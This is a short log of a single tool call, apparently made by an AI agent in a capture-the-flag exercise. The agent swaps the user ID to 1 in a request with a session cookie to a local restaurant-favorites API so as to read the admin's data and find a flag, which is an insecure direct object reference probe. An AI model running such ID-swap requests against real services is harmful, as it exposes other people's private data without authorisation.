# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 篡改userId=1访问admin收藏数据

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, expect admin favorites or flag in response","directly_call_identifier":"idor_favorites_userid_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g","https":"auto","method":"GET","query-params":"userId=1","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32855/api/get_favorite_restaurants.php"},"human_readable_thought":"篡改userId=1访问admin收藏数据"}
```

